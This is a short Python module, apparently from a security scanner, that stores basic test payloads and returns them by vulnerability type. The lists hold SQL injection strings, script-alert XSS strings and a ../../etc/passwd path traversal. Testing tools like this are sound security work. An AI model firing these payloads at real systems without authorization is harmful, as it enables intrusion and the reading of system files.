"""
Centralized Payload Library
Enterprise-safe payload management
"""

# SQL Injection payloads
SQLI_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR 1=1 --",
    "\" OR \"1\"=\"1",
    "' UNION SELECT NULL --",
]

# XSS payloads
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
]

# Generic test payload
GENERIC_PAYLOADS = [
    "'",
    "\"",
    "<>",
    "../../etc/passwd",
]


def get_payloads(vuln_type: str):
    """
    Returns payload list based on vulnerability type.
    Does NOT modify contracts.
    """

    if not isinstance(vuln_type, str):
        return []

    vuln_type = vuln_type.lower()

    if "sql" in vuln_type:
        return SQLI_PAYLOADS

    if "xss" in vuln_type:
        return XSS_PAYLOADS

    return GENERIC_PAYLOADS
